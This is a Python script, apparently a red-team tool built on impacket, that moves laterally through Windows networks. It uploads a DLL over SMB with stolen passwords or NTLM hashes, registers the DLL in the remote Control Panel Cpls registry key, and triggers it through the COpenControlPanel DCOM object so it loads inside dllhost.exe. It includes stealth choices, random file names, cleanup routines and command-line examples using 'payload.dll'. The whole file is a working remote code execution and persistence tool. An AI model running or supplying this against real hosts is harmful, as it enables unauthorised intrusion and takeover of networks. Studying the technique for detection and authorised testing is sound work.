#!/usr/bin/env python3
"""
CPL DCOM Trigger - Lateral Movement via Control Panel Items

Technique: Abuse COpenControlPanel DCOM object to load DLLs remotely
- DLL loads in dllhost.exe (COM Surrogate) 
- No cmd.exe/powershell.exe spawned
- Can be used for both execution and persistence

Based on research by Kaspersky (Haidar Kabibo):
https://securelist.com/lateral-movement-via-dcom-abusing-control-panel/118232/
https://github.com/klsecservices/CPLDCOMTrigger

CLSID: {06622D85-6856-4460-8DE1-A81921B41C4B} (COpenControlPanel)
IID:   {D11AD862-66DE-4DF4-BF6C-1F5621996AF1} (IOpenControlPanel)

Registry: HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Control Panel\\Cpls

Author: Security Research
Purpose: Red Team / Penetration Testing Education
"""

import sys
import logging
import argparse
import random
import string
from impacket import uuid
from impacket.dcerpc.v5.dcomrt import DCOMConnection
from impacket.dcerpc.v5.dcom.oaut import string_to_bin
from impacket.dcerpc.v5 import transport, rrp
from impacket.smbconnection import SMBConnection

logging.basicConfig(level=logging.INFO, format='[%(levelname)s] %(message)s')
logger = logging.getLogger(__name__)

# COpenControlPanel DCOM object
CLSID_COpenControlPanel = '06622D85-6856-4460-8DE1-A81921B41C4B'
IID_IOpenControlPanel = uuid.uuidtup_to_bin(('D11AD862-66DE-4DF4-BF6C-1F5621996AF1', '0.0'))

# Registry path for Control Panel items
CPL_REGISTRY_PATH = 'Software\\Microsoft\\Windows\\CurrentVersion\\Control Panel\\Cpls'
CPL_REGISTRY_PARENT = 'Software\\Microsoft\\Windows\\CurrentVersion\\Control Panel'
CPL_REGISTRY_BASE = 'Software\\Microsoft\\Windows\\CurrentVersion'


class CPLDCOMTrigger:
    """
    CPL DCOM Trigger for lateral movement
    
    Workflow:
    1. Upload DLL to target (optional)
    2. Register DLL path in Control Panel registry
    3. Trigger via DCOM IOpenControlPanel::Open()
    4. DLL loads in dllhost.exe
    5. Cleanup registry and DLL (optional)
    """
    
    def __init__(self, target: str, username: str, password: str,
                 domain: str = '', hashes: str = None):
        self.target = target
        self.username = username
        self.password = password
        self.domain = domain
        self.lmhash = ''
        self.nthash = ''
        
        if hashes:
            if ':' in hashes:
                self.lmhash, self.nthash = hashes.split(':')
            else:
                self.nthash = hashes
                
        self.dcom = None
        self.uploaded_path = None
        self.registry_name = None
        
    def connect_dcom(self) -> bool:
        """Connect to target via DCOM"""
        logger.info(f"[*] Connecting to {self.target} via DCOM...")
        try:
            self.dcom = DCOMConnection(
                self.target,
                self.username,
                self.password,
                self.domain,
                self.lmhash,
                self.nthash
            )
            logger.info("[+] DCOM connected")
            return True
        except Exception as e:
            logger.error(f"[-] DCOM connection failed: {e}")
            return False
            
    def disconnect_dcom(self):
        """Disconnect DCOM"""
        if self.dcom:
            try:
                self.dcom.disconnect()
            except:
                pass
                
    def _get_smb_connection(self) -> SMBConnection:
        """Create SMB connection"""
        smb = SMBConnection(self.target, self.target)
        smb.login(self.username, self.password, self.domain, self.lmhash, self.nthash)
        return smb
        
    def _get_rrp_connection(self):
        """Create Remote Registry connection"""
        stringbinding = f'ncacn_np:{self.target}[\\pipe\\winreg]'
        rpctransport = transport.DCERPCTransportFactory(stringbinding)
        
        if self.username:
            rpctransport.set_credentials(
                self.username, self.password, self.domain,
                self.lmhash, self.nthash
            )
            
        dce = rpctransport.get_dce_rpc()
        dce.connect()
        dce.bind(rrp.MSRPC_UUID_RRP)
        return dce

    # =========================================================================
    # Upload DLL
    # =========================================================================
    
    def upload_dll(self, dll_path: str, remote_path: str = None) -> str:
        """
        Upload DLL to target
        
        Args:
            dll_path: Local path to DLL file
            remote_path: Remote path (default: C:\\Windows\\Temp\\<random>.dll)
            
        Returns:
            Full remote path where DLL was uploaded
        """
        logger.info(f"[*] Uploading DLL: {dll_path}")
        
        # Read DLL
        with open(dll_path, 'rb') as f:
            dll_bytes = f.read()
            
        logger.info(f"[*] DLL size: {len(dll_bytes)} bytes")
        
        # Generate random filename if not specified
        if not remote_path:
            filename = ''.join(random.choices(string.ascii_lowercase, k=8)) + '.dll'
            remote_path = f"C:\\Windows\\Temp\\{filename}"
            
        # Convert to SMB path
        if remote_path.upper().startswith("C:\\"):
            smb_path = remote_path[3:]
        else:
            smb_path = remote_path
            remote_path = f"C:\\{remote_path}"
            
        logger.info(f"[*] Remote path: {remote_path}")
        
        try:
            smb = self._get_smb_connection()
            
            tid = smb.connectTree("C$")
            fid = smb.createFile(tid, smb_path)
            smb.writeFile(tid, fid, dll_bytes)
            smb.closeFile(tid, fid)
            smb.disconnectTree(tid)
            smb.close()
            
            logger.info(f"[+] DLL uploaded successfully")
            self.uploaded_path = remote_path
            return remote_path
            
        except Exception as e:
            logger.error(f"[-] Upload failed: {e}")
            raise

    # =========================================================================
    # Registry Operations
    # =========================================================================
    
    def register_cpl(self, dll_path: str, name: str = None) -> bool:
        """
        Register DLL in Control Panel registry
        
        Args:
            dll_path: Full path to DLL on target
            name: Registry value name (default: random)
            
        Registry: HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Control Panel\\Cpls
        """
        if not name:
            name = ''.join(random.choices(string.ascii_lowercase, k=6))
            
        logger.info(f"[*] Registering CPL in registry...")
        logger.info(f"[*] Name: {name}")
        logger.info(f"[*] Path: {dll_path}")
        
        try:
            dce = self._get_rrp_connection()
            
            # Open HKEY_CURRENT_USER
            resp = rrp.hOpenCurrentUser(dce)
            hRootKey = resp['phKey']
            
            # Try to open Cpls key
            hKey = None
            try:
                resp = rrp.hBaseRegOpenKey(
                    dce, hRootKey, CPL_REGISTRY_PATH,
                    samDesired=rrp.KEY_ALL_ACCESS
                )
                hKey = resp['phkResult']
            except Exception:
                # Key doesn't exist, create it
                logger.info("[*] Creating registry path...")
                hKey = self._create_cpl_registry_path(dce, hRootKey)
                
            if not hKey:
                raise Exception("Failed to open/create registry key")
                
            # Set the value
            rrp.hBaseRegSetValue(dce, hKey, name, rrp.REG_EXPAND_SZ, dll_path)
            
            rrp.hBaseRegCloseKey(dce, hKey)
            rrp.hBaseRegCloseKey(dce, hRootKey)
            dce.disconnect()
            
            logger.info(f"[+] Registry key created")
            self.registry_name = name
            return True
            
        except Exception as e:
            logger.error(f"[-] Registry operation failed: {e}")
            raise
            
    def _create_cpl_registry_path(self, dce, hRootKey):
        """Create the full registry path if it doesn't exist"""
        # Try to open Control Panel key
        hParent = None
        try:
            resp = rrp.hBaseRegOpenKey(
                dce, hRootKey, CPL_REGISTRY_PARENT,
                samDesired=rrp.KEY_ALL_ACCESS
            )
            hParent = resp['phkResult']
        except Exception:
            # Create Control Panel key
            resp = rrp.hBaseRegOpenKey(
                dce, hRootKey, CPL_REGISTRY_BASE,
                samDesired=rrp.KEY_ALL_ACCESS
            )
            hBase = resp['phkResult']
            resp = rrp.hBaseRegCreateKey(dce, hBase, 'Control Panel')
            hParent = resp['phkResult']
            rrp.hBaseRegCloseKey(dce, hBase)
            
        # Create Cpls key
        resp = rrp.hBaseRegCreateKey(dce, hParent, 'Cpls')
        hKey = resp['phkResult']
        rrp.hBaseRegCloseKey(dce, hParent)
        
        return hKey
        
    def unregister_cpl(self, name: str) -> bool:
        """
        Remove CPL entry from registry
        
        Args:
            name: Registry value name to delete
        """
        logger.info(f"[*] Removing registry entry: {name}")
        
        try:
            dce = self._get_rrp_connection()
            
            resp = rrp.hOpenCurrentUser(dce)
            hRootKey = resp['phKey']
            
            resp = rrp.hBaseRegOpenKey(
                dce, hRootKey, CPL_REGISTRY_PATH,
                samDesired=rrp.KEY_ALL_ACCESS
            )
            hKey = resp['phkResult']
            
            # Delete the value
            rrp.hBaseRegDeleteValue(dce, hKey, name)
            
            rrp.hBaseRegCloseKey(dce, hKey)
            rrp.hBaseRegCloseKey(dce, hRootKey)
            dce.disconnect()
            
            logger.info(f"[+] Registry entry removed")
            return True
            
        except Exception as e:
            logger.error(f"[-] Failed to remove registry entry: {e}")
            return False

    # =========================================================================
    # DCOM Trigger
    # =========================================================================
    
    def trigger(self, cpl_name: str = 'x') -> bool:
        """
        Trigger CPL loading via DCOM IOpenControlPanel::Open()
        
        Args:
            cpl_name: Any string (triggers all registered CPLs)
            
        Note: The call may return an error but DLL still loads
        """
        logger.info(f"[*] Triggering via DCOM COpenControlPanel...")
        
        if not self.dcom:
            if not self.connect_dcom():
                return False
                
        try:
            # Create COpenControlPanel instance with IOpenControlPanel interface
            iInterface = self.dcom.CoCreateInstanceEx(
                string_to_bin(CLSID_COpenControlPanel),
                IID_IOpenControlPanel
            )
            
            # IOpenControlPanel::Open method
            # HRESULT Open([in] LPCWSTR pszName, [in] LPCWSTR pszPage, [in] IUnknown* punkSite)
            #
            # We need to call Open() which is at vtable index 3
            # The method triggers loading of all registered CPL DLLs
            
            from impacket.dcerpc.v5.ndr import NDRCALL
            from impacket.dcerpc.v5.dtypes import LPWSTR, DWORD
            from impacket.dcerpc.v5.dcomrt import PMInterfacePointer
            from impacket.dcerpc.v5.dtypes import NULL
            
            class IOpenControlPanel_Open(NDRCALL):
                opnum = 3
                structure = (
                    ('pszName', LPWSTR),
                    ('pszPage', LPWSTR),
                    ('punkSite', PMInterfacePointer),
                )
                
            request = IOpenControlPanel_Open()
            request['pszName'] = cpl_name + '\x00'
            request['pszPage'] = NULL
            request['punkSite'] = NULL
            
            dce = iInterface.get_dce_rpc()
            
            try:
                dce.request(request)
            except Exception as e:
                # Error is expected - DLL still loads
                logger.debug(f"Open() returned: {e}")
                
            logger.info(f"[+] DCOM trigger sent")
            logger.info(f"[+] DLL should now be loaded in dllhost.exe on target")
            return True
            
        except Exception as e:
            logger.error(f"[-] DCOM trigger failed: {e}")
            return False

    # =========================================================================
    # Cleanup
    # =========================================================================
    
    def delete_dll(self, dll_path: str) -> bool:
        """
        Delete DLL from target
        
        Args:
            dll_path: Full path to DLL on target
        """
        logger.info(f"[*] Deleting DLL: {dll_path}")
        
        # Convert to SMB path
        if dll_path.upper().startswith("C:\\"):
            smb_path = dll_path[3:]
        else:
            smb_path = dll_path
            
        try:
            smb = self._get_smb_connection()
            smb.deleteFile("C$", smb_path)
            smb.close()
            
            logger.info(f"[+] DLL deleted")
            return True
            
        except Exception as e:
            logger.error(f"[-] Failed to delete DLL: {e}")
            return False
            
    def cleanup(self, dll_path: str = None, registry_name: str = None) -> bool:
        """
        Full cleanup - remove registry entry and delete DLL
        
        Args:
            dll_path: Path to DLL (uses self.uploaded_path if not specified)
            registry_name: Registry value name (uses self.registry_name if not specified)
        """
        logger.info(f"[*] Running cleanup...")
        
        success = True
        
        # Remove registry entry
        reg_name = registry_name or self.registry_name
        if reg_name:
            if not self.unregister_cpl(reg_name):
                success = False
        else:
            logger.warning("[!] No registry name specified")
            
        # Delete DLL
        path = dll_path or self.uploaded_path
        if path:
            if not self.delete_dll(path):
                success = False
        else:
            logger.warning("[!] No DLL path specified")
            
        if success:
            logger.info(f"[+] Cleanup complete")
        else:
            logger.warning("[!] Cleanup completed with errors")
            
        return success

    # =========================================================================
    # High-level Operations
    # =========================================================================
    
    def execute(self, dll_path: str = None, dll_bytes: bytes = None,
                remote_path: str = None, registry_name: str = None) -> bool:
        """
        Full execution: upload (if needed), register, and trigger
        
        Args:
            dll_path: Local path to DLL file
            dll_bytes: DLL content as bytes
            remote_path: Remote path for DLL (default: random in Temp)
            registry_name: Registry value name (default: random)
        """
        try:
            # Upload if DLL provided
            if dll_path:
                remote_path = self.upload_dll(dll_path, remote_path)
            elif dll_bytes:
                # Write bytes to temp file and upload
                import tempfile
                import os
                with tempfile.NamedTemporaryFile(delete=False, suffix='.dll') as f:
                    f.write(dll_bytes)
                    temp_path = f.name
                try:
                    remote_path = self.upload_dll(temp_path, remote_path)
                finally:
                    os.unlink(temp_path)
            elif not remote_path:
                logger.error("[-] Must specify dll_path, dll_bytes, or remote_path")
                return False
                
            # Register in registry
            self.register_cpl(remote_path, registry_name)
            
            # Trigger via DCOM
            self.trigger()
            
            return True
            
        except Exception as e:
            logger.error(f"[-] Execution failed: {e}")
            import traceback
            traceback.print_exc()
            return False


def main():
    banner = r'''
╔════════════════════════════════════════════════════════════════════╗
║              CPL DCOM Trigger - Lateral Movement                   ║
║                                                                    ║
║  Technique: COpenControlPanel DCOM object abuse                    ║
║  Process:   DLL loads in dllhost.exe (COM Surrogate)               ║
║  Registry:  HKCU\...\Control Panel\Cpls                            ║
║                                                                    ║
║  Based on research by Kaspersky (Haidar Kabibo)                    ║
╚════════════════════════════════════════════════════════════════════╝
'''
    print(banner)
    
    parser = argparse.ArgumentParser(
        description='CPL DCOM Trigger for Lateral Movement',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=r'''
Actions:
  --upload      Upload DLL to target
  --register    Register DLL in Control Panel registry  
  --trigger     Trigger via DCOM (loads registered CPLs)
  --execute     Full chain: upload + register + trigger
  --cleanup     Remove registry entry and delete DLL

Examples:
  # Full execution - upload DLL and trigger
  %(prog)s domain/user:pass@target --execute --dll payload.dll
  
  # Use existing DLL on target
  %(prog)s domain/user:pass@target --execute --remote-path 'C:\Windows\Temp\evil.dll'
  
  # Step by step
  %(prog)s domain/user:pass@target --upload --dll payload.dll
  %(prog)s domain/user:pass@target --register --remote-path 'C:\Windows\Temp\xxx.dll' --name mycpl
  %(prog)s domain/user:pass@target --trigger
  
  # Cleanup
  %(prog)s domain/user:pass@target --cleanup --remote-path 'C:\Windows\Temp\xxx.dll' --name mycpl
  
  # Using NTLM hash
  %(prog)s domain/user@target -hashes :NTHASH --execute --dll payload.dll
        '''
    )
    
    # Target (positional)
    parser.add_argument('target', help='[[domain/]username[:password]@]<target>')
    
    # Authentication
    parser.add_argument('-hashes', metavar='LMHASH:NTHASH', help='NTLM hashes')
    
    # Actions
    action_group = parser.add_argument_group('Actions')
    action_group.add_argument('--upload', action='store_true', help='Upload DLL to target')
    action_group.add_argument('--register', action='store_true', help='Register DLL in registry')
    action_group.add_argument('--trigger', action='store_true', help='Trigger via DCOM')
    action_group.add_argument('--execute', action='store_true', help='Full chain (upload + register + trigger)')
    action_group.add_argument('--cleanup', action='store_true', help='Remove registry entry and delete DLL')
    
    # Options
    options_group = parser.add_argument_group('Options')
    options_group.add_argument('--dll', metavar='FILE', help='Local DLL file to upload')
    options_group.add_argument('--remote-path', metavar='PATH', help='Remote path for DLL')
    options_group.add_argument('--name', metavar='NAME', help='Registry value name')
    
    # Other
    parser.add_argument('-v', '--verbose', action='store_true', help='Verbose output')
    parser.add_argument('-debug', action='store_true', help='Debug output')
    
    args = parser.parse_args()
    
    if args.verbose:
        logging.getLogger().setLevel(logging.DEBUG)
    if args.debug:
        logging.getLogger().setLevel(logging.DEBUG)
        logging.getLogger('impacket').setLevel(logging.DEBUG)
    
    # Parse target
    domain = ''
    username = ''
    password = ''
    target = args.target
    
    if '@' in target:
        creds, target = target.rsplit('@', 1)
        if '/' in creds:
            domain, creds = creds.split('/', 1)
        if ':' in creds:
            username, password = creds.split(':', 1)
        else:
            username = creds
            
    if not username:
        logger.error("[-] Username required")
        sys.exit(1)
        
    # Create trigger instance
    trigger = CPLDCOMTrigger(
        target=target,
        username=username,
        password=password,
        domain=domain,
        hashes=args.hashes
    )
    
    try:
        # Execute action
        if args.execute:
            # Full chain
            if not args.dll and not args.remote_path:
                logger.error("[-] Specify --dll or --remote-path")
                sys.exit(1)
                
            success = trigger.execute(
                dll_path=args.dll,
                remote_path=args.remote_path,
                registry_name=args.name
            )
            
        elif args.upload:
            if not args.dll:
                logger.error("[-] Specify --dll")
                sys.exit(1)
            trigger.upload_dll(args.dll, args.remote_path)
            success = True
            
        elif args.register:
            if not args.remote_path:
                logger.error("[-] Specify --remote-path")
                sys.exit(1)
            success = trigger.register_cpl(args.remote_path, args.name)
            
        elif args.trigger:
            success = trigger.trigger()
            
        elif args.cleanup:
            success = trigger.cleanup(
                dll_path=args.remote_path,
                registry_name=args.name
            )
            
        else:
            parser.print_help()
            sys.exit(0)
            
    except KeyboardInterrupt:
        logger.info("\n[!] Interrupted")
        success = False
    except Exception as e:
        logger.error(f"[-] Error: {e}")
        import traceback
        traceback.print_exc()
        success = False
    finally:
        trigger.disconnect_dcom()
        
    sys.exit(0 if success else 1)


if __name__ == '__main__':
    main()